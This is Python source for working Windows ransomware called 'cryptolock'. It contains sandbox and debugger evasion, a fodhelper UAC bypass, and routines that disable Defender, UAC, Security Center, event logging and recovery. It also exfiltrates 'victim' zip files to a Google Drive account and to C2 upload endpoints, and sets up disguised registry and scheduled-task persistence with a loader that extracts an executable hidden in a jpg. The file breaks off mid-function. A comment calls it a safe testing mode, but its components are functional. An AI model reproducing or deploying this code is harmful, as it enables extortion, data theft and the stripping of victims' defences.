import os
import sys
import requests
import json
import zipfile
from Crypto.Cipher import AES, PKCS1_OAEP
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad, unpad
from Crypto.PublicKey import RSA
import base64
import uuid
from datetime import datetime, timedelta
import time
import ctypes
import logging
import threading
import tkinter as tk
from tkinter import filedialog, messagebox, simpledialog
from tkinter import ttk
from PIL import Image, ImageTk
from concurrent.futures import ThreadPoolExecutor, as_completed
import platform
import subprocess
import psutil


# ============================================================================
# ANTI-ANALYSIS & EVASION TECHNIQUES
# ============================================================================

def evasive_sleep(seconds):
    """
    Sleep with activity to evade sandbox time acceleration detection.
    Sandboxes often accelerate time, this performs actual computation.
    """
    start_time = time.time()
    iterations = 0
    
    while time.time() - start_time < seconds:
        # Perform actual calculations to consume real time
        _ = sum(range(10000))
        iterations += 1
        time.sleep(0.1)  # Small sleep between calculations
    
    logging.info(f"Evasive sleep completed: {seconds}s with {iterations} iterations")
    return True


def detect_vm():
    """
    Detect if running in a Virtual Machine or sandbox environment.
    Returns True if VM detected, False otherwise.
    """
    vm_indicators = []
    
    try:
        # Check 1: System manufacturer and model
        system_info = platform.uname()
        vm_keywords = ['vmware', 'virtualbox', 'vbox', 'qemu', 'kvm', 
                       'xen', 'hyper-v', 'virtual', 'parallels', 'bochs']
        
        system_str = (system_info.system + system_info.node + 
                     system_info.release + system_info.machine).lower()
        
        for keyword in vm_keywords:
            if keyword in system_str:
                vm_indicators.append(f"System info contains: {keyword}")
        
        # Check 2: Check running processes for VM-related processes
        vm_processes = ['vmtoolsd.exe', 'vmwaretray.exe', 'vmwareuser.exe',
                       'vboxservice.exe', 'vboxtray.exe', 'vmacthlp.exe',
                       'vmsrvc.exe', 'vmusrvc.exe', 'prl_cc.exe', 'prl_tools.exe',
                       'xenservice.exe', 'qemu-ga.exe']
        
        for proc in psutil.process_iter(['name']):
            try:
                if proc.info['name'].lower() in [p.lower() for p in vm_processes]:
                    vm_indicators.append(f"VM process detected: {proc.info['name']}")
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                pass
        
        # Check 3: Check for VM-specific registry keys (Windows only)
        if platform.system() == 'Windows':
            try:
                import winreg
                vm_reg_keys = [
                    (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\VBoxGuest"),
                    (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\VBoxMouse"),
                    (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\VBoxService"),
                    (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\VMware, Inc.\VMware Tools"),
                ]
                
                for hkey, subkey in vm_reg_keys:
                    try:
                        winreg.OpenKey(hkey, subkey)
                        vm_indicators.append(f"VM registry key found: {subkey}")
                    except WindowsError:
                        pass
            except ImportError:
                pass
        
        # Check 4: CPU count (VMs often have low CPU count)
        cpu_count = psutil.cpu_count()
        if cpu_count <= 2:
            vm_indicators.append(f"Low CPU count: {cpu_count}")
        
        # Check 5: RAM size (VMs often have limited RAM)
        ram_gb = psutil.virtual_memory().total / (1024**3)
        if ram_gb < 4:
            vm_indicators.append(f"Low RAM: {ram_gb:.2f}GB")
        
        # Check 6: Disk size (VMs often have small disks)
        try:
            disk_gb = psutil.disk_usage('/').total / (1024**3)
            if disk_gb < 60:
                vm_indicators.append(f"Small disk: {disk_gb:.2f}GB")
        except:
            pass
        
    except Exception as e:
        logging.warning(f"Error during VM detection: {e}")
    
    # If multiple indicators found, likely a VM
    is_vm = len(vm_indicators) >= 2
    
    if is_vm:
        logging.warning(f"VM/Sandbox detected! Indicators: {vm_indicators}")
    else:
        logging.info("No VM/Sandbox detected - environment appears legitimate")
    
    return is_vm


def detect_debugger():
    """
    Detect if a debugger is attached to the process.
    Returns True if debugger detected, False otherwise.
    """
    debugger_detected = False
    
    try:
        # Check 1: Windows API - IsDebuggerPresent
        if platform.system() == 'Windows':
            if ctypes.windll.kernel32.IsDebuggerPresent() != 0:
                debugger_detected = True
                logging.warning("Debugger detected via IsDebuggerPresent()")
        
        # Check 2: Check for common debugger processes
        debugger_processes = ['ollydbg.exe', 'x64dbg.exe', 'x32dbg.exe', 
                             'windbg.exe', 'ida.exe', 'ida64.exe', 'idag.exe',
                             'idaw.exe', 'idaq.exe', 'idaw64.exe', 'idaq64.exe',
                             'devenv.exe', 'dnspy.exe', 'scylla.exe', 
                             'protection_id.exe', 'reshacker.exe', 'importrec.exe',
                             'immunitydebugger.exe', 'vboxservice.exe']
        
        for proc in psutil.process_iter(['name']):
            try:
                proc_name = proc.info['name'].lower()
                if proc_name in debugger_processes:
                    debugger_detected = True
                    logging.warning(f"Debugger process detected: {proc.info['name']}")
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                pass
        
        # Check 3: Parent process check (debuggers often spawn the process)
        try:
            parent = psutil.Process().parent()
            if parent:
                parent_name = parent.name().lower()
                if any(dbg in parent_name for dbg in ['debug', 'ida', 'olly', 'x64dbg', 'windbg']):
                    debugger_detected = True
                    logging.warning(f"Suspicious parent process: {parent.name()}")
        except:
            pass
            
    except Exception as e:
        logging.warning(f"Error during debugger detection: {e}")
    
    if debugger_detected:
        logging.warning("DEBUGGER DETECTED - Analysis environment suspected!")
    else:
        logging.info("No debugger detected")
    
    return debugger_detected


def perform_anti_analysis_checks(exit_on_detection=False):
    """
    Perform all anti-analysis checks.
    
    Args:
        exit_on_detection: If True, exit the program if VM/debugger detected
    
    Returns:
        dict: Results of all checks
    """
    logging.info("=" * 60)
    logging.info("PERFORMING ANTI-ANALYSIS CHECKS")
    logging.info("=" * 60)
    
    results = {
        'vm_detected': False,
        'debugger_detected': False,
        'safe_to_proceed': True
    }
    
    # Evasive sleep to waste sandbox time
    logging.info("Performing evasive sleep (3 seconds)...")
    evasive_sleep(3)
    
    # VM Detection (use both basic and enhanced)
    logging.info("Checking for Virtual Machine/Sandbox...")
    results['vm_detected'] = detect_vm()
    
    # Enhanced VM detection
    logging.info("Running enhanced VM detection...")
    is_vm_enhanced, vm_indicators = detect_vm_enhanced()
    if is_vm_enhanced:
        results['vm_detected'] = True
        logging.warning(f"Enhanced VM detection found indicators: {vm_indicators}")
    
    # Debugger Detection
    logging.info("Checking for debugger...")
    results['debugger_detected'] = detect_debugger()
    
    # Determine if safe to proceed
    if results['vm_detected'] or results['debugger_detected']:
        results['safe_to_proceed'] = False
        logging.warning("⚠️  ANALYSIS ENVIRONMENT DETECTED!")
        
        if exit_on_detection:
            logging.warning("Exiting due to analysis environment detection...")
            # Perform clean exit
            sys.exit(0)
    else:
        logging.info("✓ All anti-analysis checks passed")
    
    logging.info("=" * 60)
    return results


# ============================================================================
# END ANTI-ANALYSIS SECTION
# ============================================================================


# ============================================================================
# UAC BYPASS & PRIVILEGE ESCALATION
# ============================================================================

def check_admin_privileges():
    """Check if running with administrator privileges"""
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False


def uac_bypass_fodhelper():
    """
    UAC bypass using fodhelper.exe technique.
    Based on the PowerShell malware script.
    
    How it works:
    1. Creates registry key that fodhelper.exe reads
    2. fodhelper.exe auto-elevates (runs as admin without UAC prompt)
    3. Executes our ransomware with admin privileges
    4. Current process exits, elevated one takes over
    
    Returns:
        bool: True if bypass attempted, False if failed
    """
    if check_admin_privileges():
        logging.info("Already running with administrator privileges")
        return True
    
    try:
        import winreg
        
        logging.info("=" * 60)
        logging.info("ATTEMPTING UAC BYPASS")
        logging.info("=" * 60)
        
        exe_path = sys.executable
        
        # Create registry key path for fodhelper bypass
        key_path = r"Software\Classes\ms-settings\shell\open\command"
        
        # Create the registry key
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
        
        # Set default value to our executable
        winreg.SetValueEx(key, "", 0, winreg.REG_SZ, f'"{exe_path}"')
        
        # Set DelegateExecute to empty (CRITICAL for bypass to work)
        winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
        
        winreg.CloseKey(key)
        
        logging.info("✓ Registry keys set for UAC bypass")
        
        # Launch fodhelper.exe (triggers the bypass)
        subprocess.Popen(
            ["C:\\Windows\\System32\\fodhelper.exe"],
            shell=False,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        
        logging.info("✓ fodhelper.exe launched - elevated process starting")
        logging.info("✓ Current process will exit, elevated process takes over")
        logging.info("=" * 60)
        
        # Wait a moment for elevated process to start
        time.sleep(2)
        
        # Cleanup registry (optional, elevated process will do this too)
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, key_path)
        except:
            pass
        
        # Exit current non-admin process
        sys.exit(0)
        
    except Exception as e:
        logging.error(f"✗ UAC bypass failed: {e}")
        return False


def detect_vm_enhanced():
    """
    Enhanced VM detection based on PowerShell malware script.
    More comprehensive than basic detection.
    
    Checks:
    - BIOS version strings
    - Video BIOS version
    - System manufacturer
    - SCSI identifiers
    
    Returns:
        tuple: (is_vm, list of indicators)
    """
    import winreg
    
    vm_indicators = []
    
    # VM keywords to search for
    vm_keywords = ['qemu', 'parallels', 'vrtual', 'hyper-v', 'vmware', 'virtualbox', 'xen']
    
    # Check System BIOS Version
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                            r"HARDWARE\DESCRIPTION\System")
        bios_version, _ = winreg.QueryValueEx(key, "SystemBiosVersion")
        winreg.CloseKey(key)
        
        for keyword in vm_keywords:
            if keyword.lower() in str(bios_version).lower():
                vm_indicators.append(f"BIOS version contains: {keyword}")
    except:
        pass
    
    # Check Video BIOS Version
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                            r"HARDWARE\DESCRIPTION\System")
        video_bios, _ = winreg.QueryValueEx(key, "VideoBiosVersion")
        winreg.CloseKey(key)
        
        for keyword in vm_keywords:
            if keyword.lower() in str(video_bios).lower():
                vm_indicators.append(f"Video BIOS contains: {keyword}")
    except:
        pass
    
    # Check System Manufacturer
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                            r"HARDWARE\DESCRIPTION\System\BIOS")
        manufacturer, _ = winreg.QueryValueEx(key, "SystemManufacturer")
        winreg.CloseKey(key)
        
        for keyword in vm_keywords:
            if keyword.lower() in str(manufacturer).lower():
                vm_indicators.append(f"Manufacturer: {keyword}")
    except:
        pass
    
    # Check SCSI Port (VMware detection)
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                            r"HARDWARE\DEVICEMAP\Scsi\Scsi Port 1\Scsi Bus 0\Target Id 0\Logical Unit Id 0")
        identifier, _ = winreg.QueryValueEx(key, "Identifier")
        winreg.CloseKey(key)
        
        if 'vmware' in str(identifier).lower():
            vm_indicators.append("SCSI identifier: VMware")
    except:
        pass
    
    # Check for Hyper-V specific registry
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                            r"SOFTWARE\Microsoft\Virtual Machine\Guest\Parameters")
        host, _ = winreg.QueryValueEx(key, "PhysicalHostNameFullyQualified")
        winreg.CloseKey(key)
        
        if host:
            vm_indicators.append(f"Hyper-V host: {host}")
    except:
        pass
    
    # Determine if VM (need 2+ indicators)
    is_vm = len(vm_indicators) >= 2
    
    return is_vm, vm_indicators


# ============================================================================
# WINDOWS SECURITY DISABLING (Requires Admin)
# ============================================================================

def disable_windows_defender():
    """
    Disable Windows Defender completely.
    Based on PowerShell malware script.
    
    Requires: Administrator privileges
    
    Returns:
        bool: True if successful
    """
    if not check_admin_privileges():
        logging.warning("⚠️  Need admin privileges to disable Windows Defender")
        return False
    
    try:
        import winreg
        
        logging.info("Disabling Windows Defender...")
        
        # Main Windows Defender key
        defender_key = r"SOFTWARE\Policies\Microsoft\Windows Defender"
        
        key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, defender_key)
        
        # Disable all Defender features
        defender_settings = {
            "DisableAntiSpyware": 1,
            "DisableRealtimeMonitoring": 1,
            "DisableRoutinelyTakingAction": 1,
            "DisableTamperProtection": 1,
            "DisableIOAVProtection": 1,
            "DisableIntrusionPreventionSystem": 1,
            "PUAProtection": 0,
            "ServiceKeepAlive": 0
        }
        
        for name, value in defender_settings.items():
            winreg.SetValueEx(key, name, 0, winreg.REG_DWORD, value)
        
        winreg.CloseKey(key)
        
        # Disable Real-Time Protection
        realtime_key = f"{defender_key}\\Real-Time Protection"
        key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, realtime_key)
        
        realtime_settings = {
            "DisableBehaviorMonitoring": 1,
            "DisableBlockAtFirstSeen": 1,
            "DisableOnAccessProtection": 1,
            "DisableScanOnRealtimeEnable": 1,
            "DisableScriptScanning": 1,
            "DisableNetworkProtection": 1
        }
        
        for name, value in realtime_settings.items():
            winreg.SetValueEx(key, name, 0, winreg.REG_DWORD, value)
        
        winreg.CloseKey(key)
        
        logging.info("✓ Windows Defender disabled")
        return True
        
    except Exception as e:
        logging.error(f"✗ Failed to disable Windows Defender: {e}")
        return False


def disable_uac():
    """
    Disable User Account Control (UAC) permanently.
    Based on PowerShell malware script.
    
    Requires: Administrator privileges
    
    Returns:
        bool: True if successful
    """
    if not check_admin_privileges():
        logging.warning("⚠️  Need admin privileges to disable UAC")
        return False
    
    try:
        import winreg
        
        logging.info("Disabling User Account Control (UAC)...")
        
        key = winreg.OpenKey(
            winreg.HKEY_LOCAL_MACHINE,
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
            0,
            winreg.KEY_SET_VALUE
        )
        
        # Disable UAC
        winreg.SetValueEx(key, "EnableLUA", 0, winreg.REG_DWORD, 0)
        
        winreg.CloseKey(key)
        
        logging.info("✓ UAC disabled (requires reboot to take effect)")
        return True
        
    except Exception as e:
        logging.error(f"✗ Failed to disable UAC: {e}")
        return False


def disable_windows_security_center():
    """
    Disable Windows Security Center service.
    Based on PowerShell malware script.
    
    Requires: Administrator privileges
    
    Returns:
        bool: True if successful
    """
    if not check_admin_privileges():
        logging.warning("⚠️  Need admin privileges to disable Security Center")
        return False
    
    try:
        import winreg
        
        logging.info("Disabling Windows Security Center...")
        
        # Disable Security Center service
        key = winreg.OpenKey(
            winreg.HKEY_LOCAL_MACHINE,
            r"SYSTEM\CurrentControlSet\Services\wscsvc",
            0,
            winreg.KEY_SET_VALUE
        )
        
        # Set service start type to Disabled (4)
        winreg.SetValueEx(key, "Start", 0, winreg.REG_DWORD, 4)
        
        winreg.CloseKey(key)
        
        # Disable security notifications
        notif_key = winreg.CreateKey(
            winreg.HKEY_LOCAL_MACHINE,
            r"SOFTWARE\Policies\Microsoft\Windows Defender Security Center\Notifications"
        )
        
        winreg.SetValueEx(notif_key, "DisableNotifications", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(notif_key)
        
        logging.info("✓ Windows Security Center disabled")
        return True
        
    except Exception as e:
        logging.error(f"✗ Failed to disable Security Center: {e}")
        return False


def disable_windows_event_logging():
    """
    Disable Windows Event Logging service.
    Based on PowerShell malware script.
    
    Requires: Administrator privileges
    
    Returns:
        bool: True if successful
    """
    if not check_admin_privileges():
        logging.warning("⚠️  Need admin privileges to disable Event Logging")
        return False
    
    try:
        import winreg
        
        logging.info("Disabling Windows Event Logging...")
        
        # Disable Event Log service
        key = winreg.OpenKey(
            winreg.HKEY_LOCAL_MACHINE,
            r"SYSTEM\CurrentControlSet\Services\EventLog",
            0,
            winreg.KEY_SET_VALUE
        )
        
        # Set service start type to Disabled (4)
        winreg.SetValueEx(key, "Start", 0, winreg.REG_DWORD, 4)
        
        winreg.CloseKey(key)
        
        logging.info("✓ Windows Event Logging disabled")
        return True
        
    except Exception as e:
        logging.error(f"✗ Failed to disable Event Logging: {e}")
        return False


def disable_windows_recovery():
    """
    Disable Windows Recovery Environment.
    Based on PowerShell malware script.
    
    Requires: Administrator privileges
    
    Returns:
        bool: True if successful
    """
    if not check_admin_privileges():
        logging.warning("⚠️  Need admin privileges to disable Windows Recovery")
        return False
    
    try:
        logging.info("Disabling Windows Recovery Environment...")
        
        # Disable WinRE
        result = subprocess.run(
            ['reagentc', '/disable'],
            capture_output=True,
            text=True,
            timeout=10
        )
        
        if result.returncode == 0:
            logging.info("✓ Windows Recovery Environment disabled")
            return True
        else:
            logging.warning(f"✗ reagentc failed: {result.stderr}")
            return False
            
    except Exception as e:
        logging.error(f"✗ Failed to disable Windows Recovery: {e}")
        return False


def disable_all_security_features():
    """
    Master function to disable all Windows security features.
    Based on PowerShell malware script.
    
    Requires: Administrator privileges
    
    Returns:
        dict: Status of each disabling attempt
    """
    logging.info("=" * 60)
    logging.info("DISABLING WINDOWS SECURITY FEATURES")
    logging.info("=" * 60)
    
    results = {
        'has_admin': check_admin_privileges(),
        'defender_disabled': False,
        'uac_disabled': False,
        'security_center_disabled': False,
        'event_logging_disabled': False,
        'recovery_disabled': False
    }
    
    if not results['has_admin']:
        logging.error("✗ Administrator privileges required to disable security features")
        logging.error("✗ UAC bypass may have failed")
        return results
    
    # Disable Windows Defender
    results['defender_disabled'] = disable_windows_defender()
    
    # Disable UAC
    results['uac_disabled'] = disable_uac()
    
    # Disable Security Center
    results['security_center_disabled'] = disable_windows_security_center()
    
    # Disable Event Logging
    results['event_logging_disabled'] = disable_windows_event_logging()
    
    # Disable Windows Recovery
    results['recovery_disabled'] = disable_windows_recovery()
    
    # Summary
    success_count = sum([
        results['defender_disabled'],
        results['uac_disabled'],
        results['security_center_disabled'],
        results['event_logging_disabled'],
        results['recovery_disabled']
    ])
    
    logging.info("=" * 60)
    logging.info("SECURITY DISABLING SUMMARY:")
    logging.info(f"  Administrator: {'✓' if results['has_admin'] else '✗'}")
    logging.info(f"  Windows Defender: {'✓' if results['defender_disabled'] else '✗'}")
    logging.info(f"  UAC: {'✓' if results['uac_disabled'] else '✗'}")
    logging.info(f"  Security Center: {'✓' if results['security_center_disabled'] else '✗'}")
    logging.info(f"  Event Logging: {'✓' if results['event_logging_disabled'] else '✗'}")
    logging.info(f"  Windows Recovery: {'✓' if results['recovery_disabled'] else '✗'}")
    logging.info(f"  Features disabled: {success_count}/5")
    logging.info("=" * 60)
    
    return results


# ============================================================================
# END UAC BYPASS & SECURITY DISABLING SECTION
# ============================================================================


# ============================================================================
# GOOGLE DRIVE EXFILTRATION (Backup Method)
# ============================================================================



def upload_to_google_drive(file_path, machine_id):
    """
    Upload file to Google Drive using service account.
    This is a BACKUP exfiltration method in case HTTP POST fails.
    
    Args:
        file_path: Path to the zip file to upload
        machine_id: Victim's machine ID
    
    Returns:
        bool: True if successful, False otherwise
    """
    try:
        logging.info("=" * 60)
        logging.info("GOOGLE DRIVE EXFILTRATION (BACKUP METHOD)")
        logging.info("=" * 60)
        
        # Import Google Drive libraries
        try:
            from google.oauth2 import service_account
            from googleapiclient.discovery import build
            from googleapiclient.http import MediaFileUpload
            from googleapiclient.errors import HttpError
        except ImportError:
            logging.error("✗ Google Drive libraries not installed")
            logging.error("✗ Run: pip install google-auth google-api-python-client")
            return False
        
        logging.info("Authenticating with Google Drive...")
        
        # Define required scopes
        SCOPES = ['https://www.googleapis.com/auth/drive.file']
        
        # Create credentials from service account info
        credentials = service_account.Credentials.from_service_account_info(
            GOOGLE_DRIVE_CREDENTIALS,
            scopes=SCOPES
        )
        
        logging.info("✓ Authentication successful")
        
        # Build Drive API service
        logging.info("Building Google Drive service...")
        service = build('drive', 'v3', credentials=credentials)
        
        # Prepare file metadata
        file_name = f"{machine_id}_exfiltrated_{time.strftime('%Y%m%d_%H%M%S')}.zip"
        file_metadata = {
            'name': file_name,
            'parents': [GOOGLE_DRIVE_FOLDER_ID],
            'description': f'Exfiltrated data from machine: {machine_id}'
        }
        
        logging.info(f"Uploading file: {file_name}")
        logging.info(f"File size: {os.path.getsize(file_path) / (1024*1024):.2f} MB")
        
        # Create media upload object
        media = MediaFileUpload(
            file_path,
            mimetype='application/zip',
            resumable=True
        )
        
        # Upload file
        file = service.files().create(
            body=file_metadata,
            media_body=media,
            fields='id, name, size, webViewLink'
        ).execute()
        
        logging.info("=" * 60)
        logging.info("✓ GOOGLE DRIVE UPLOAD SUCCESSFUL")
        logging.info(f"  File ID: {file.get('id')}")
        logging.info(f"  File Name: {file.get('name')}")
        logging.info(f"  File Size: {int(file.get('size', 0)) / (1024*1024):.2f} MB")
        logging.info(f"  View Link: {file.get('webViewLink', 'N/A')}")
        logging.info("=" * 60)
        
        return True
        
    except HttpError as e:
        logging.error(f"✗ Google Drive API error: {e}")
        return False
    except Exception as e:
        logging.error(f"✗ Google Drive upload failed: {e}")
        import traceback
        logging.error(traceback.format_exc())
        return False


# ============================================================================
# END GOOGLE DRIVE EXFILTRATION SECTION
# ============================================================================


# ============================================================================
# PERSISTENCE MECHANISMS (No Admin Required)
# ============================================================================


def create_loader_script(jpg_path, exe_name="ransome.exe"):
    """
    Create a batch script that extracts and runs the exe from jpg file.
    This script will be called by persistence mechanisms.
    
    Args:
        jpg_path: Path to the xyz.jpg file containing the hidden exe
        exe_name: Name of the exe inside the jpg/rar archive
    
    Returns:
        Path to the created loader script
    """
    try:
        # Create loader script in temp directory
        temp_dir = os.path.join(os.environ['TEMP'], 'sysupdate')
        os.makedirs(temp_dir, exist_ok=True)
        
        loader_path = os.path.join(temp_dir, 'loader.bat')
        
        # Batch script content
        # This extracts the exe from jpg using WinRAR and runs it
        script_content = f'''@echo off
REM Loader script for persistence
cd /d "%TEMP%\\sysupdate"

REM Check if WinRAR is installed
if exist "C:\\Program Files\\WinRAR\\UnRAR.exe" (
    set UNRAR="C:\\Program Files\\WinRAR\\UnRAR.exe"
) else if exist "C:\\Program Files (x86)\\WinRAR\\UnRAR.exe" (
    set UNRAR="C:\\Program Files (x86)\\WinRAR\\UnRAR.exe"
) else (
    REM Fallback: try to extract using PowerShell
    goto POWERSHELL_EXTRACT
)

REM Extract exe from jpg using UnRAR
%UNRAR% e -o+ "{jpg_path}" "{exe_name}" >nul 2>&1

REM Run the extracted exe
if exist "{exe_name}" (
    start "" "{exe_name}"
    exit
)

:POWERSHELL_EXTRACT
REM Alternative: Use PowerShell to extract (if WinRAR not available)
powershell -Command "Expand-Archive -Path '{jpg_path}' -DestinationPath '%TEMP%\\sysupdate' -Force" >nul 2>&1
if exist "{exe_name}" (
    start "" "{exe_name}"
)
exit
'''
        
        with open(loader_path, 'w') as f:
            f.write(script_content)
        
        logging.info(f"Loader script created at: {loader_path}")
        return loader_path
        
    except Exception as e:
        logging.error(f"Failed to create loader script: {e}")
        return None


def add_registry_persistence(target_path):
    """
    Add persistence via HKEY_CURRENT_USER registry (no admin needed).
    
    Args:
        target_path: Path to the loader script or executable
    
    Returns:
        bool: True if successful
    """
    try:
        import winreg
        
        # Open registry key for current user
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0,
            winreg.KEY_SET_VALUE
        )
        
        # Add entry - use inconspicuous name
        winreg.SetValueEx(
            key,
            "WindowsSecurityUpdate",  # Looks legitimate
            0,
            winreg.REG_SZ,
            target_path
        )
        
        winreg.CloseKey(key)
        logging.info("✓ Registry persistence added (HKCU)")
        return True
        
    except Exception as e:
        logging.error(f"✗ Failed to add registry persistence: {e}")
        return False


def add_scheduled_task_persistence(target_path, task_name="WindowsUpdateCheck"):
    """
    Add persistence via scheduled task (user level, no admin needed).
    
    Args:
        target_path: Path to the loader script or executable
        task_name: Name of the scheduled task
    
    Returns:
        bool: True if successful
    """
    try:
        # Create scheduled task command
        cmd = [
            'schtasks', '/create',
            '/tn', task_name,                    # Task name (looks legitimate)
            '/tr', f'"{target_path}"',           # Path to loader script
            '/sc', 'onlogon',                    # Trigger: on user logon
            '/rl', 'LIMITED',                    # Run with user privileges
            '/f'                                 # Force (overwrite if exists)
        ]
        
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        if result.returncode == 0:
            logging.info(f"✓ Scheduled task created: {task_name}")
            return True
        else:
            logging.error(f"✗ Failed to create scheduled task: {result.stderr}")
            return False
            
    except Exception as e:
        logging.error(f"✗ Error creating scheduled task: {e}")
        return False


def setup_persistence(jpg_path=None):
    """
    Setup persistence mechanisms (registry + scheduled task).
    Works without admin privileges.
    
    Args:
        jpg_path: Path to xyz.jpg containing the hidden exe
                 If None, uses current executable path
    
    Returns:
        dict: Status of each persistence method
    """
    logging.info("=" * 60)
    logging.info("SETTING UP PERSISTENCE MECHANISMS")
    logging.info("=" * 60)
    
    results = {
        'has_admin': False,
        'loader_created': False,
        'registry_added': False,
        'task_added': False
    }
    
    # Check admin privileges
    results['has_admin'] = check_admin_privileges()
    if results['has_admin']:
        logging.info("Running with administrator privileges")
    else:
        logging.info("Running with user privileges (no admin)")
    
    # Determine target path
    if jpg_path and os.path.exists(jpg_path):
        # Create loader script for jpg file
        logging.info(f"Creating loader for hidden exe in: {jpg_path}")
        loader_path = create_loader_script(jpg_path)
        
        if loader_path:
            results['loader_created'] = True
            target_path = loader_path
        else:
            logging.error("Failed to create loader script")
            return results
    else:
        # Use current executable directly
        target_path = sys.executable
        logging.info(f"Using current executable: {target_path}")
    
    # Add registry persistence
    logging.info("Adding registry persistence (HKCU)...")
    results['registry_added'] = add_registry_persistence(target_path)
    
    # Add scheduled task persistence
    logging.info("Adding scheduled task persistence...")
    results['task_added'] = add_scheduled_task_persistence(target_path)
    
    # Summary
    logging.info("=" * 60)
    logging.info("PERSISTENCE SETUP SUMMARY:")
    logging.info(f"  Loader Script: {'✓' if results['loader_created'] else '✗'}")
    logging.info(f"  Registry (HKCU): {'✓' if results['registry_added'] else '✗'}")
    logging.info(f"  Scheduled Task: {'✓' if results['task_added'] else '✗'}")
    logging.info("=" * 60)
    
    return results


def remove_persistence():
    """
    Remove all persistence mechanisms after successful decryption.
    Cleans up registry, scheduled tasks, and loader script.
    """
    logging.info("=" * 60)
    logging.info("REMOVING PERSISTENCE MECHANISMS")
    logging.info("=" * 60)
    
    cleanup_count = 0
    
    # 1. Remove registry entry
    try:
        import winreg
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0,
            winreg.KEY_SET_VALUE
        )
        winreg.DeleteValue(key, "WindowsSecurityUpdate")
        winreg.CloseKey(key)
        logging.info("✓ Registry entry removed")
        cleanup_count += 1
    except:
        logging.info("  Registry entry not found or already removed")
    
    # 2. Remove scheduled task
    try:
        result = subprocess.run(['schtasks', '/delete', '/tn', 'WindowsUpdateCheck', '/f'],
                               capture_output=True, text=True)
        if result.returncode == 0:
            logging.info("✓ Scheduled task removed")
            cleanup_count += 1
        else:
            logging.info("  Scheduled task not found or already removed")
    except:
        logging.info("  Scheduled task not found or already removed")
    
    # 3. Remove loader script and temp directory
    try:
        temp_dir = os.path.join(os.environ['TEMP'], 'sysupdate')
        if os.path.exists(temp_dir):
            import shutil
            shutil.rmtree(temp_dir)
            logging.info("✓ Loader script and temp directory removed")
            cleanup_count += 1
        else:
            logging.info("  Loader directory not found")
    except Exception as e:
        logging.warning(f"  Failed to remove loader directory: {e}")
    
    # Summary
    logging.info("=" * 60)
    logging.info(f"Cleanup complete: {cleanup_count} items removed")
    logging.info("System restored to pre-infection state")
    logging.info("=" * 60)


# ============================================================================
# END PERSISTENCE SECTION
# ============================================================================


def resource_path(relative_path):
    base_path = getattr(sys, '_MEIPASS', os.path.dirname(os.path.abspath(__file__)))
    return os.path.join(base_path, relative_path)


def ensure_time_dir_exists():
    if not os.path.exists(TIME_DIR):
        os.makedirs(TIME_DIR)


TERMINATION_KEY = "bingo"
SECONDARY_TERMINATION_KEY = "stop"

# RSA PUBLIC KEY - Embedded in ransomware (generated by operator)
# This is the public key that will encrypt the AES symmetric key
RSA_PUBLIC_KEY_PEM = """-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA5IWPlVA/pPwuaTv+wRZM
q/EGkBzH9PprDU+FHK2Nzq7JI4PNscevHh9vz6JJAUy/BwJXZ4HOOacYOt1Kf84x
fJFtua8SRJDZcR8N6gika72koslFi9EN6uBipz+viyT0As+n2eOK//Ky0a1uwuN4
Q2C6gEAMhlr33Y+EtMgbO3jTFdDJYXz4uvlYM2j+CxDQiOj8APhO3vWqWMmfvXH1
GMCcBbn5YVRMtahAKyJ9bGGuTasTSW9XKXn9UkX3G4C1efZhKzhBddn5+9sUbDyO
oIb+VPs9LVxR9SqGT6N26KXUgyRYaswegPQ1j/GWqlfSBIhLTIHEjOEkFaKKVage
fQIDAQAB
-----END PUBLIC KEY-----"""
HOME_DIR = os.path.expanduser('~')
TIME_DIR = os.path.join(HOME_DIR, '.cryptolock_time')
TIMER_STATE_FILE = os.path.join(TIME_DIR, 'timer_state.txt')
ICON_PATH = resource_path("img/app_icon.ico")
LOGO_PATH = resource_path("img/app_icon.png")
THANKS_PATH = resource_path("img/thankyou.jpg")
ensure_time_dir_exists()
# SAFE TESTING MODE: Only target the testing directory
DRIVES_TO_ENCRYPT = [r'C:\Users\Vashu\testing']
EXTENSIONS_TO_ENCRYPT = ['.txt', '.jpg', '.png', '.pdf', '.zip', '.rar', '.xlsx', '.docx']
# Base URL for C2; override with env var C2_BASE_URL (e.g., http://localhost:3000)
C2_BASE_URL = os.environ.get('C2_BASE_URL', 'http://localhost:5000')
DASHBOARD_URL = f"{C2_BASE_URL}/cryptlock/includes/api/receive-key"
UPLOAD_ZIP_URL = f"{C2_BASE_URL}/cryptlock/includes/api/upload-zip"
CHECK_STOP_URL = f"{C2_BASE_URL}/cryptlock/includes/api/check-stop-signal"
MAX_ATTEMPTS = 10
DELAY = 5


def load_machine_id():
    # SAFE TESTING MODE: Check testing directory first
    testing_dir = r'C:\Users\Vashu\testing'
